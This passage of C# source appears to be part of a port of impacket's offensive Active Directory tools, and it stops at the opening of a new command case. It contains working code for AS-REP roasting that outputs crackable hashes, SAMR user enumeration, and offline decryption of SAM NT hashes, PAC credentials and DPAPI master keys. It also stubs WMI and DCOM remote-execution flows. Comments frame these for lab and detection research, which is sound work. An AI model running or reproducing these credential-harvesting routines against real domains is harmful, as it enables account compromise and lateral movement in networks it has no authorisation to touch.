            // RC4 disabled? Retry asking for AES, like impacket.
            if (!resp.IsAsRep && resp.ErrorCode == Krb5Constants.KdcErrEtypeNoSupp)
            {
                byte[] aesReq = AsReq.Build(realm, account, nonce, till,
                    new[] { Krb5Constants.Aes256CtsHmacSha1, Krb5Constants.Aes128CtsHmacSha1 });
                resp = KerberosResponse.Parse(KerberosTcpClient.SendReceive(kdcHost, aesReq));
            }

            if (resp.IsAsRep)
            {
                Console.WriteLine(AsRepRoast.Hashcat(resp.EncPartEtype, account, realm, resp.EncPartCipher));
            }
            else
            {
                Console.Error.WriteLine($"[-] {account}: {Krb5Constants.DescribeError(resp.ErrorCode)}");
            }
        }

        if (targetUser is not null)
        {
            Console.WriteLine($"Roasting {targetUser}@{realm} via KDC {host}:88 (GetNPUsers.py)");
            Roast(host, realm, targetUser);
            return 0;
        }

        // Discover roastable accounts: DONT_REQ_PREAUTH set, not disabled, not a computer.
        const int UF_DONT_REQUIRE_PREAUTH = 0x400000;
        const int UF_ACCOUNTDISABLE = 0x000002;
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = bindUser.Contains('@') ? bindUser : $"{bindUser}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, ldapPort, bindName, bindPassword, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        LdapFilter filter = LdapFilter.AllOf(
            LdapFilter.Extensible("1.2.840.113556.1.4.803", "userAccountControl", UF_DONT_REQUIRE_PREAUTH.ToString()),
            LdapFilter.Negate(LdapFilter.Extensible("1.2.840.113556.1.4.803", "userAccountControl", UF_ACCOUNTDISABLE.ToString())),
            LdapFilter.Negate(LdapFilter.Equal("objectCategory", "computer")));
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter,
            new[] { "sAMAccountName", "userAccountControl" }, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for accounts without Kerberos pre-auth (GetNPUsers.py)");
        Console.WriteLine();
        if (entries.Count == 0)
        {
            Console.WriteLine("No accounts with UF_DONT_REQUIRE_PREAUTH found.");
            return 0;
        }

        foreach (SearchEntry e in entries)
        {
            string sam = e.Get("sAMAccountName");
            if (!string.IsNullOrEmpty(sam))
            {
                Roast(host, realm, sam);
            }
        }

        return 0;
    }

    case "ldap-signing":
    {
        // CheckLDAPStatus.py (signing portion): probe whether the DC enforces LDAP signing.
        // Does an unsigned GSS-SPNEGO NTLM bind on 389; a DC that requires signing answers the
        // final bind with strongerAuthRequired (result 8). No credentials needed.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: ldap-signing <host> <domain> [port]");
            return 2;
        }

        string host = args[1];
        string domain = args[2];
        int port = args.Length >= 4 ? int.Parse(args[3]) : 389;

        using (LdapConnection ldap = LdapConnection.Connect(host, port))
        {
            LdapBindResponse result = ldap.NtlmSigningProbe(domain);
            bool required = result.StrongerAuthRequired;

            Console.WriteLine($"LDAP signing on {host}:{port}");
            Console.WriteLine($"  Signing required: {required}");
            Console.WriteLine($"  Final bind result: {result.ResultCode}" +
                (string.IsNullOrEmpty(result.DiagnosticMessage) ? string.Empty : $" ({result.DiagnosticMessage})"));
        }

        // LDAPS posture (the channel-binding precondition half of CheckLDAPStatus): can we reach the DC
        // over TLS on 636? If so, report the negotiated TLS and the server certificate — a TLS-protected
        // channel is what lets a simple bind (and channel binding / EPA) work on a hardened DC.
        int ldapsPort = 636;
        Console.WriteLine();
        Console.WriteLine($"LDAPS on {host}:{ldapsPort}");
        try
        {
            using LdapConnection tls = LdapConnection.ConnectTls(host, ldapsPort, host);
            Console.WriteLine($"  Available:   yes ({tls.TlsProtocol}, {tls.TlsCipher})");
            Console.WriteLine($"  Server cert: subject {tls.ServerCertSubject}");
            Console.WriteLine($"               issuer  {tls.ServerCertIssuer}");
            Console.WriteLine("  -> LDAPS is reachable: run the LDAP tools with -ldaps to bind over TLS");
            Console.WriteLine("     (a simple bind then works even when plaintext 389 is refused).");
        }
        catch (Exception ex) when (ex is System.Net.Sockets.SocketException or System.IO.IOException or System.Security.Authentication.AuthenticationException or TimeoutException)
        {
            Console.WriteLine($"  Available:   no ({ex.GetType().Name}: {ex.Message})");
        }

        return 0;
    }

    case "rpc-dump-tcp":
    {
        // DCERPC directly over TCP (ncacn_ip_tcp) to the endpoint mapper on 135 —
        // no SMB, anonymous bind — then enumerate the endpoint's interfaces via
        // mgmt inq_if_ids. Demonstrates the TCP transport the rpcdump.py / epmapper
        // path uses.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: rpc-dump-tcp <host> [port]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 135;

        DcerpcPipe pipe = DcerpcPipe.OverTcp(host, port);
        DcerpcBindAck ack = pipe.Bind(DcerpcInterface.Mgmt);
        if (!ack.Accepted)
        {
            Console.Error.WriteLine($"Bind rejected (result {ack.Result}, reason {ack.Reason}).");
            return 1;
        }

        IReadOnlyList<DcerpcInterfaceId> ifaces = Mgmt.InquireInterfaceIds(pipe);
        pipe.Close();

        Console.WriteLine($"RPC interfaces on {host}:{port} over ncacn_ip_tcp (mgmt inq_if_ids, {ifaces.Count}):");
        foreach (DcerpcInterfaceId iface in ifaces)
        {
            Console.WriteLine($"  {iface}");
        }

        return 0;
    }

    case "dcom-ping":
    {
        // IObjectExporter::ServerAlive2 (MS-DCOM 3.1.2.5.1.6) over ncacn_ip_tcp (TCP/135): a DCOM
        // liveness probe needing no authentication. Returns the server COMVERSION and its object-
        // resolver (OR) string/security bindings. This is the DCOM substrate under wmiexec/wmiquery/
        // dcomexec; a non-Windows target (e.g. the lab Samba DC) serves no IObjectExporter and the
        // bind is rejected — the probe is still emitted on the wire for detection research.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: dcom-ping <host> [port=135]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 135;

        try
        {
            var dcom = new DcomClient(host, port);
            ServerAlive2Result alive = dcom.ServerAlive2();
            Console.WriteLine($"DCOM ServerAlive2 on {host}:{port}:");
            Console.WriteLine($"  Server COMVERSION: {alive.ServerVersion.MajorVersion}.{alive.ServerVersion.MinorVersion}");
            Console.WriteLine($"  OR string bindings ({alive.OrBindings.StringBindings.Count}):");
            foreach (StringBinding b in alive.OrBindings.StringBindings)
            {
                Console.WriteLine($"    [tower {b.TowerId}] {b.NetworkAddr}");
            }

            Console.WriteLine($"  OR security bindings ({alive.OrBindings.SecurityBindings.Count}):");
            foreach (SecurityBinding s in alive.OrBindings.SecurityBindings)
            {
                Console.WriteLine($"    authnSvc {s.AuthnSvc} principal '{s.PrincipalName}'");
            }
        }
        catch (DcomNotSupportedException ex)
        {
            Console.Error.WriteLine(ex.Message);
            return 1;
        }

        return 0;
    }

    case "wmiquery":
    {
        // impacket examples/wmiquery.py: run a WQL query over WMI/DCOM. Flow: NTLM-sealed
        // RemoteCreateInstance(CLSID_WbemLevel1Login) on the activator (TCP/135), resolve the OXID to a
        // dynamic endpoint, NTLMLogin(//./root/cimv2) -> IWbemServices, then IWbemServices::ExecQuery
        // (opnum 20) carrying the WQL text. The query returns an IEnumWbemClassObject; decoding the
        // enumerated CIM objects (IEnumWbemClassObject::Next) needs the MS-WMIO encoded-object codec,
        // which is Windows-target-pending (see docs/PORTING_STATUS.md). The lab Samba DC serves no DCOM
        // activator, so the activator bind is rejected and the authenticated activation is still emitted.
        string wqUsage = "usage: wmiquery <[domain/]user[:password]@host> <wql-query> [epm-port=135]";
        if (args.Length < 3)
        {
            Console.Error.WriteLine(wqUsage);
            return 2;
        }

        Creds wq = Creds.ResolveOrExit(args, 1, wqUsage);
        string wqQuery = args[wq.NextIndex];
        int wqPort = args.Length > wq.NextIndex + 1 ? int.Parse(args[wq.NextIndex + 1]) : 135;

        try
        {
            Console.WriteLine($"[*] Activating WbemLevel1Login on {wq.Host} and logging in to {WmiConstants.RootCimV2} ...");
            (DcerpcPipe wqPipe, Guid wqServices) = DcomWmi.Login(
                wq.Host, wq.DomainOrEmpty, wq.User, wq.PasswordOrEmpty, wqPort);
            Console.WriteLine($"[+] IWbemServices IPID {wqServices}");
            Console.WriteLine($"[*] ExecQuery: {wqQuery}");
            byte[] wqResp = wqPipe.Call(
                WmiConstants.OpnumExecQuery, WmiRequests.BuildExecQuery(wqQuery), wqServices);
            wqPipe.Close();
            ObjRef? wqEnum = WmiRequests.ParseReturnedInterface(wqResp);
            if (wqEnum?.Ipid is Guid wqEnumIpid)
            {
                Console.WriteLine($"[+] IEnumWbemClassObject IPID {wqEnumIpid}");
            }

            Console.WriteLine("[!] Enumerating rows (IEnumWbemClassObject::Next) needs the MS-WMIO CIM");
            Console.WriteLine("    object codec, which is Windows-target-pending.");
        }
        catch (DcomNotSupportedException ex)
        {
            Console.Error.WriteLine(ex.Message);
            return 1;
        }

        return 0;
    }

    case "wmiexec":
    {
        // impacket examples/wmiexec.py: command execution via WMI/DCOM Win32_Process::Create. Flow as
        // wmiquery, then IWbemServices::GetObject("Win32_Process") (opnum 6) to resolve the class, whose
        // method is driven via IWbemServices::ExecMethod (opnum 24). Building the ExecMethod in-params
        // (the "Create" method's CommandLine) needs the MS-WMIO encoded-object codec, which is
        // Windows-target-pending; this command drives the activation + login + GetObject so the
        // authenticated DCOM/WMI traffic is emitted for detection research. Lab-only exec.
        string weUsage = "usage: wmiexec <[domain/]user[:password]@host> <command> [epm-port=135]";
        if (args.Length < 3)
        {
            Console.Error.WriteLine(weUsage);
            return 2;
        }

        Creds we = Creds.ResolveOrExit(args, 1, weUsage);
        string weCommand = args[we.NextIndex];
        int wePort = args.Length > we.NextIndex + 1 ? int.Parse(args[we.NextIndex + 1]) : 135;

        try
        {
            Console.WriteLine($"[*] Activating WbemLevel1Login on {we.Host} and logging in to {WmiConstants.RootCimV2} ...");
            (DcerpcPipe wePipe, Guid weServices) = DcomWmi.Login(
                we.Host, we.DomainOrEmpty, we.User, we.PasswordOrEmpty, wePort);
            Console.WriteLine($"[+] IWbemServices IPID {weServices}");
            Console.WriteLine("[*] GetObject(Win32_Process)");
            byte[] weResp = wePipe.Call(
                WmiConstants.OpnumGetObject, WmiRequests.BuildGetObject("Win32_Process"), weServices);
            wePipe.Close();
            ObjRef? weObj = WmiRequests.ParseReturnedInterface(weResp);
            if (weObj?.Ipid is Guid weObjIpid)
            {
                Console.WriteLine($"[+] Win32_Process class object IPID {weObjIpid}");
            }

            Console.WriteLine($"[!] Running '{weCommand}' via Win32_Process::Create (ExecMethod) needs the");
            Console.WriteLine("    MS-WMIO CIM in-params codec, which is Windows-target-pending.");
        }
        catch (DcomNotSupportedException ex)
        {
            Console.Error.WriteLine(ex.Message);
            return 1;
        }

        return 0;
    }

    case "dcomexec":
    {
        // impacket examples/dcomexec.py: command execution through a DCOM application object (default
        // MMC20.Application; also ShellWindows / ShellBrowserWindow). Flow: NTLM-sealed
        // RemoteCreateInstance(CLSID_MMC20) on the activator (TCP/135) for IID_IDispatch, resolve the
        // OXID. Invoking the object's method (MMC20.Application -> Document.ActiveView.ExecuteShellCommand
        // via IDispatch::Invoke, opnum 6) needs the IDispatch/VARIANT codec, which is
        // Windows-target-pending; this command drives the activation so the authenticated DCOM traffic
        // is emitted for detection research. Lab-only exec.
        string deUsage = "usage: dcomexec <[domain/]user[:password]@host> <command> [epm-port=135]";
        if (args.Length < 3)
        {
            Console.Error.WriteLine(deUsage);
            return 2;
        }

        Creds de = Creds.ResolveOrExit(args, 1, deUsage);
        string deCommand = args[de.NextIndex];
        int dePort = args.Length > de.NextIndex + 1 ? int.Parse(args[de.NextIndex + 1]) : 135;

        try
        {
            Console.WriteLine($"[*] Activating MMC20.Application ({DcomConstants.CLSID_MMC20Application}) on {de.Host} ...");
            DcerpcPipe deActivator = DcerpcPipe.OverTcp(de.Host, dePort);
            DcerpcBindAck deAck = deActivator.BindAuthenticated(
                DcomClient.ScmActivatorInterface, de.DomainOrEmpty, de.User, de.PasswordOrEmpty,
                DcerpcAuthLevel.PacketPrivacy);
            if (!deAck.Accepted)
            {
                deActivator.Close();
                throw new DcomNotSupportedException(
                    $"IRemoteSCMActivator bind rejected (result {deAck.Result}, reason {deAck.Reason}); " +
                    "the target does not serve DCOM activation (not a Windows host?).");
            }

            ActivationResult deAct = DcomClient.CreateInstance(
                deActivator, DcomConstants.CLSID_MMC20Application, DcomConstants.IID_IDispatch);
            deActivator.Close();
            Console.WriteLine($"[+] MMC20.Application activated; OXID 0x{deAct.Oxid:x16}");
            if (deAct.InterfaceIpid is Guid deIpid)
            {
                Console.WriteLine($"[+] IDispatch IPID {deIpid}");
            }

            Console.WriteLine($"[!] Running '{deCommand}' via Document.ActiveView.ExecuteShellCommand");
            Console.WriteLine("    (IDispatch::Invoke) needs the IDispatch/VARIANT codec, which is");
            Console.WriteLine("    Windows-target-pending.");
        }
        catch (DcomNotSupportedException ex)
        {
            Console.Error.WriteLine(ex.Message);
            return 1;
        }

        return 0;
    }

    case "rpcmap":
    {
        // impacket rpcmap.py: map which RPC interfaces are reachable at an endpoint.
        // Over ncacn_ip_tcp (default DC:135): (1) bind the mgmt interface and list the
        // registered interface ids (rpc_mgmt_inq_if_ids) — the rpcdump path — then
        // (2) brute-bind each well-known interface UUID at the endpoint and report
        // BIND_ACK vs BIND_NAK. The bind-scan is what distinguishes rpcmap from
        // rpcdump: it tells you which interfaces answer *directly* at this transport
        // endpoint (on TCP/135 only the endpoint mapper + mgmt do; the rest live on
        // dynamic ports). Every BIND we send offers the modern-Windows NDR v2 + NDR64
        // + BTFN presentation-context list (divergent from impacket's single NDR v2
        // context; see docs/WIRE_DIFF.md), so the scan carries the realistic Windows
        // bind shape on each probe.
        //
        // We deliberately do NOT port impacket's 287-entry epm.KNOWN_UUIDS UUID->DLL
        // cosmetic hint table: it is a name-annotation convenience, not wire behaviour,
        // and transcribing it by hand risks unfaithful guesses. Names resolve against
        // our real named-interface set (DcerpcInterface.NameOf).
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: rpcmap <host> [port=135]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 135;

        // 1. mgmt inq_if_ids (registered interface ids at the endpoint).
        Console.WriteLine($"Registered interfaces at {host}:{port} (mgmt inq_if_ids):");
        try
        {
            DcerpcPipe mgmt = DcerpcPipe.OverTcp(host, port);
            DcerpcBindAck mack = mgmt.Bind(DcerpcInterface.Mgmt);
            if (mack.Accepted)
            {
                IReadOnlyList<DcerpcInterfaceId> ids = Mgmt.InquireInterfaceIds(mgmt);
                if (ids.Count == 0)
                {
                    Console.WriteLine("  (none returned)");
                }
                foreach (DcerpcInterfaceId id in ids)
                {
                    Console.WriteLine($"  {id}");
                }
            }
            else
            {
                Console.WriteLine($"  mgmt bind rejected ({mack.PduType}, result {mack.Result}, reason {mack.Reason}); skipping enum");
            }

            mgmt.Close();
        }
        catch (Exception ex)
        {
            Console.WriteLine($"  mgmt enum failed: {ex.Message}");
        }

        // 2. brute-bind scan over the well-known interfaces.
        var scan = new[]
        {
            DcerpcInterface.Epm, DcerpcInterface.Mgmt, DcerpcInterface.Drsuapi,
            DcerpcInterface.Samr, DcerpcInterface.Lsarpc, DcerpcInterface.Srvsvc,
            DcerpcInterface.Wkssvc, DcerpcInterface.Svcctl, DcerpcInterface.Winreg,
            DcerpcInterface.Tsch,
        };

        Console.WriteLine($"Bind scan at {host}:{port} over ncacn_ip_tcp:");
        int reachable = 0;
        foreach (DcerpcInterface iface in scan)
        {
            string verdict;
            try
            {
                DcerpcPipe pipe = DcerpcPipe.OverTcp(host, port);
                DcerpcBindAck ack = pipe.Bind(iface);
                if (ack.Accepted)
                {
                    verdict = "BIND_ACK  (reachable)";
                    reachable++;
                }
                else if (ack.PduType == DcerpcPduType.BindNak)
                {
                    verdict = $"BIND_NAK  (not reachable; reject reason {ack.Reason})";
                }
                else
                {
                    // A BIND_ACK whose context was provider-rejected: the endpoint
                    // answered but does not host this interface (reason 1 =
                    // abstract_syntax_not_supported).
                    verdict = $"not hosted here (ctx {ack.Result}, reason {ack.Reason})";
                }

                pipe.Close();
            }
            catch (Exception ex)
            {
                verdict = $"no response ({ex.Message})";
            }

            Console.WriteLine($"  {iface.Name,-8} {iface.Uuid} v{iface.VersionMajor}.{iface.VersionMinor,-2} -> {verdict}");
        }

        Console.WriteLine($"  => {reachable}/{scan.Length} interface(s) directly bindable at this endpoint.");
        return 0;
    }

    case "rpc-getarch":
    {
        // Detect the target RPC runtime's architecture (impacket getarch): bind the
        // endpoint mapper offering two presentation contexts — NDR (ctx 0) and NDR64
        // (ctx 1). A modern x64 Windows host accepts the NDR64 context; a 32-bit host
        // or a non-Windows stack (Samba) rejects it. No SMB, anonymous.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: rpc-getarch <host> [port]");
            return 2;
        }

        string host = args[1];
        int port = args.Length >= 3 ? int.Parse(args[2]) : 135;

        DcerpcPipe pipe = DcerpcPipe.OverTcp(host, port);
        DcerpcBindAck ack = pipe.BindProbe(
            DcerpcInterface.Mgmt, Dcerpc.Ndr64TransferSyntax, Dcerpc.Ndr64VersionMajor, Dcerpc.Ndr64VersionMinor);
        pipe.Close();

        bool ndr64Accepted = ack.Results.Count >= 2
            && ack.Results[1].Result == DcerpcBindAck.ContextResult.Acceptance;

        Console.WriteLine($"Architecture probe of {host}:{port} (NDR + NDR64 bind):");
        for (int i = 0; i < ack.Results.Count; i++)
        {
            string syntax = i == 0 ? "NDR  (32-bit)" : "NDR64 (64-bit)";
            Console.WriteLine($"  ctx {i}: {syntax,-14} -> {ack.Results[i].Result} (reason {ack.Results[i].Reason})");
        }

        Console.WriteLine(ndr64Accepted
            ? "  => NDR64 accepted: target is x64 (Windows)."
            : "  => NDR64 rejected: x86 or a non-Windows RPC stack (e.g. Samba).");
        return 0;
    }

    case "rpc-epm-map":
    {
        // Ask the endpoint mapper (TCP/135) which dynamic ncacn_ip_tcp port an
        // interface listens on — the ept_map call a Windows RPC client makes before
        // connecting to a TCP-bound service (drsuapi, samr, lsarpc, ...).
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: rpc-epm-map <host> [interface=samr] [port=135]");
            Console.Error.WriteLine("       interfaces: srvsvc wkssvc lsarpc samr svcctl winreg");
            return 2;
        }

        string host = args[1];
        string ifaceName = args.Length >= 3 ? args[2] : "samr";
        int port = args.Length >= 4 ? int.Parse(args[3]) : 135;

        DcerpcInterface? target = DcerpcInterface.ByName(ifaceName);
        if (target is null)
        {
            Console.Error.WriteLine($"Unknown interface '{ifaceName}'. Known: srvsvc wkssvc lsarpc samr svcctl winreg.");
            return 2;
        }

        DcerpcPipe pipe = DcerpcPipe.OverTcp(host, port);
        DcerpcBindAck ack = pipe.Bind(DcerpcInterface.Epm);
        if (!ack.Accepted)
        {
            Console.Error.WriteLine($"Bind to endpoint mapper rejected (result {ack.Result}, reason {ack.Reason}).");
            return 1;
        }

        EpmMapResult? mapped = Epm.MapTcp(pipe, target);
        pipe.Close();

        if (mapped is null)
        {
            Console.WriteLine($"{host}: endpoint mapper has no ncacn_ip_tcp binding for {ifaceName}.");
            return 0;
        }

        Console.WriteLine($"{ifaceName} ({target.Uuid} v{target.VersionMajor}.{target.VersionMinor}) on {host}:");
        Console.WriteLine($"  {mapped}");
        return 0;
    }

    case "rpc-samr-tcp":
    {
        // The full Windows-style RPC-over-TCP flow: ask the endpoint mapper (135)
        // for samr's dynamic port, connect straight to it over ncacn_ip_tcp, bind
        // with NTLMSSP packet privacy (sign+seal), then enumerate the SAM domains
        // and their users. No SMB anywhere — this is how a modern client reaches a
        // TCP-bound RPC service.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [epm-port=135]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int epmPort = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 135;

        // 1) Resolve samr's dynamic TCP port via the endpoint mapper.
        DcerpcPipe mapper = DcerpcPipe.OverTcp(host, epmPort);
        if (!mapper.Bind(DcerpcInterface.Epm).Accepted)
        {
            Console.Error.WriteLine("Bind to endpoint mapper rejected.");
            return 1;
        }

        EpmMapResult? mapped = Epm.MapTcp(mapper, DcerpcInterface.Samr);
        mapper.Close();
        if (mapped is null)
        {
            Console.Error.WriteLine("Endpoint mapper has no ncacn_ip_tcp binding for samr.");
            return 1;
        }

        Console.WriteLine($"samr endpoint on {host}: {mapped}  (resolved via ept_map)");

        // 2) Connect to the resolved port and bind samr with packet privacy.
        DcerpcPipe pipe = DcerpcPipe.OverTcp(host, mapped.Port);
        DcerpcBindAck ack = pipe.BindAuthenticated(
            DcerpcInterface.Samr, domain, user, password, DcerpcAuthLevel.PacketPrivacy);
        if (!ack.Accepted)
        {
            Console.Error.WriteLine($"Authenticated samr bind over TCP rejected (result {ack.Result}, reason {ack.Reason}).");
            return 1;
        }

        // 3) samrdump over TCP: connect, enumerate domains, enumerate users.
        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        Console.WriteLine($"SAM domains (over ncacn_ip_tcp, sealed): {string.Join(", ", domains.Entries.Select(d => d.Name))}");

        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is not null)
        {
            SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
            SamrEnumResult users = Samr.EnumerateUsers(pipe, dom.Handle);
            Console.WriteLine($"Users in {accountDomain} ({sid}), {users.Entries.Count}:");
            foreach (SamrRidEntry u in users.Entries)
            {
                Console.WriteLine($"  RID {u.Rid,-6} {u.Name}");
            }

            Samr.CloseHandle(pipe, dom.Handle);
        }
        else
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
        }

        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        return 0;
    }

    case "describe-ticket":
    {
        // describeTicket.py: parse a .ccache or .kirbi file and print the credential(s) it holds —
        // principals, encryption type, ticket flags, validity window, session-key and ticket sizes.
        // Offline, no network, no credentials.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: describe-ticket <file.ccache|file.kirbi>");
            return 2;
        }

        byte[] data = File.ReadAllBytes(args[1]);
        IReadOnlyList<CcacheCredential> creds;
        string format;
        if (KrbCred.IsKirbi(data))
        {
            format = "kirbi (KRB-CRED)";
            creds = KrbCred.Parse(data);
        }
        else if (KrbCred.IsCcache(data))
        {
            format = "ccache (MIT v4)";
            creds = CCache.Parse(data).Credentials;
        }
        else
        {
            Console.Error.WriteLine($"unknown ticket format (first byte 0x{(data.Length > 0 ? data[0] : 0):X2}); expected ccache (0x05) or kirbi (0x76).");
            return 1;
        }

        Console.WriteLine($"{args[1]}: {format}, {creds.Count} credential(s)");
        int n = 0;
        foreach (CcacheCredential c in creds)
        {
            Console.WriteLine($"[{n++}] {c.ClientName}@{c.ClientRealm}  ->  {c.ServerName}@{c.ServerRealm}");
            Console.WriteLine($"      etype    : {c.KeyType} ({EtypeName(c.KeyType)}), session key {c.Key.Length} bytes");
            Console.WriteLine($"      flags    : 0x{BytesToHex(c.Flags)} [{DescribeTicketFlags(c.Flags)}]");
            Console.WriteLine($"      authtime : {c.AuthTime:yyyy-MM-dd HH:mm:ss}Z   starttime: {c.StartTime:yyyy-MM-dd HH:mm:ss}Z");
            Console.WriteLine($"      endtime  : {c.EndTime:yyyy-MM-dd HH:mm:ss}Z   renew-till: {c.RenewTill:yyyy-MM-dd HH:mm:ss}Z");
            Console.WriteLine($"      ticket   : {c.Ticket.Length} bytes (DER)");
        }

        return 0;
    }

    case "keytab-list":
    {
        // keytab (impacket krb5.keytab): parse a MIT keytab v2 file and print its entries —
        // principal, name-type, enctype, kvno, timestamp and key length. Offline, no network.
        if (args.Length < 2)
        {
            Console.Error.WriteLine("usage: keytab-list <keytab-file>");
            return 2;
        }

        byte[] ktData = File.ReadAllBytes(args[1]);
        Keytab kt = Keytab.Parse(ktData);
        Console.WriteLine($"{args[1]}: MIT keytab v2 (0x{Keytab.FileFormatVersion:X4}), {kt.Entries.Count} entry/entries");
        int ktn = 0;
        foreach (KeytabEntry e in kt.Entries)
        {
            if (e.Deleted)
            {
                Console.WriteLine($"[{ktn++}] [DELETED]");
                continue;
            }

            Console.WriteLine($"[{ktn++}] {e.Principal.PrettyPrint()}  (name-type {e.Principal.NameType})");
            Console.WriteLine($"      enctype : {e.KeyBlock.KeyType} ({e.KeyBlock.PrettyKeyType()}), key {e.KeyBlock.KeyValue.Length} bytes");
            Console.WriteLine($"      kvno    : {e.Kvno}   timestamp: {e.TimestampUtc:yyyy-MM-dd HH:mm:ss}Z");
            Console.WriteLine($"      key     : {BytesToHex(e.KeyBlock.KeyValue)}");
        }

        return 0;
    }

    case "sam-decrypt":
    {
        // secretsdump.py LOCAL SAM path (offline): given the SYSTEM-hive bootKey, the SAM domain F
        // value, an account RID and its encrypted NT-hash blob, decrypt the account NT hash. Inputs
        // are hex you already extracted from the hives (e.g. via rpc-regsave / reg save). No network,
        // no credentials. Pass the 16-byte AES salt as the last arg for the modern (Win10/2016+)
        // SAM_HASH_AES scheme; omit it for the legacy RC4 scheme.
        if (args.Length < 5)
        {
            Console.Error.WriteLine("usage: sam-decrypt <bootkey-hex> <F-hex> <rid> <enc-nthash-hex> [aes-salt-hex]");
            return 2;
        }

        byte[] bootKey = Convert.FromHexString(args[1]);
        byte[] fValue = Convert.FromHexString(args[2]);
        uint rid = uint.Parse(args[3]);
        byte[] encHash = Convert.FromHexString(args[4]);
        byte[]? salt = args.Length > 5 ? Convert.FromHexString(args[5]) : null;

        byte[] hashedBootKey = SamLocalCrypto.HashedBootKey(fValue, bootKey);
        byte[] nt = SamLocalCrypto.DecryptHash(rid, encHash, SamLocalCrypto.NtPassword, hashedBootKey, salt);

        Console.WriteLine($"sam-decrypt (secretsdump LOCAL) RID {rid}, {(salt is null ? "legacy RC4" : "AES")} scheme");
        Console.WriteLine($"  hashedBootKey : {Convert.ToHexString(hashedBootKey).ToLowerInvariant()}");
        Console.WriteLine($"  NT hash       : {Convert.ToHexString(nt).ToLowerInvariant()}");
        return 0;
    }

    case "unpac-hash":
    {
        // UnPAC-the-hash (offline): given a raw PAC_CREDENTIAL_INFO buffer (as recovered from a
        // PKINIT/device-cert TGT's PAC) and the AS-REP/TGT reply key, decrypt + NDR-decode the
        // PAC_CREDENTIAL_DATA and print the user's recovered LM/NT hashes. Decrypt uses Kerberos key
        // usage KERB_NON_KERB_SALT (16). etype must match the key: 18 (AES-256, default) / 17 (AES-128)
        // / 23 (RC4). No network, no credentials sent anywhere.
        if (args.Length < 3)
        {
            Console.Error.WriteLine("usage: unpac-hash <pac-credential-info-hex> <key-hex> [etype=18]");
            return 2;
        }

        byte[] pacCredInfo = Convert.FromHexString(args[1]);
        byte[] unpacKey = Convert.FromHexString(args[2]);
        int unpacEtype = args.Length > 3 ? int.Parse(args[3]) : 18;

        PacCredentialResult res = PacCredential.Decrypt(pacCredInfo, unpacKey, unpacEtype);

        Console.WriteLine($"unpac-hash (UnPAC-the-hash) version {res.Version}, EncryptionType {res.EncryptionType}");
        foreach (SecpkgSupplementalCred c in res.Credentials)
        {
            Console.WriteLine($"  package       : {c.PackageName} ({c.Credentials.Length} bytes)");
        }
        if (res.Ntlm is { } ntlm)
        {
            Console.WriteLine($"  LM hash       : {Convert.ToHexString(ntlm.LmHash).ToLowerInvariant()}");
            Console.WriteLine($"  NT hash       : {Convert.ToHexString(ntlm.NtHash).ToLowerInvariant()}");
        }
        else
        {
            Console.WriteLine("  (no NTLM supplemental credential present)");
        }
        return 0;
    }

    case "dpapi-masterkey":
    {
        // dpapi.py masterkey mode (offline): decrypt a user DPAPI masterkey file with the owner's
        // SID + password (or NT/SHA1 hash), yielding the 64-byte master key other DPAPI blobs need.
        // No network, no credentials sent anywhere. The masterkey file is the raw file from
        // %APPDATA%\Microsoft\Protect\<SID>\<guid>.
        if (args.Length < 4)
        {
            Console.Error.WriteLine("usage: dpapi-masterkey <masterkey-file> <sid> <password|-hash nthash-or-sha1-hex>");
            return 2;
        }

        byte[] file = File.ReadAllBytes(args[1]);
        string sid = args[2];
        byte[] mkBlob = DpapiCrypto.ExtractMasterKeyBlob(file);

        byte[][] candidateKeys;
        if (args[3].Equals("-hash", StringComparison.OrdinalIgnoreCase) && args.Length > 4)
        {
            candidateKeys = DpapiCrypto.DeriveKeysFromUserkey(sid, Convert.FromHexString(args[4]));
        }
        else
        {
            (byte[] k1, byte[] k2, byte[] k3) = DpapiCrypto.DeriveKeysFromUser(sid, args[3]);
            candidateKeys = new[] { k1, k2, k3 };
        }

        Console.WriteLine($"dpapi-masterkey (offline) {args[1]}  SID {sid}");
        byte[]? masterKey = null;
        foreach (byte[] k in candidateKeys)
        {
            masterKey = DpapiCrypto.DecryptMasterKey(mkBlob, k);
            if (masterKey is not null)
            {
                Console.WriteLine($"  pre-key       : {Convert.ToHexString(k).ToLowerInvariant()}");
                break;
            }
        }

        if (masterKey is null)
        {
            Console.Error.WriteLine("  decrypt failed: none of the derived pre-keys passed the HMAC check (wrong SID/password?)");
            return 1;
        }

        Console.WriteLine($"  master key    : {Convert.ToHexString(masterKey).ToLowerInvariant()}");
        return 0;
    }

    case "dpapi-systemmasterkey":
    {
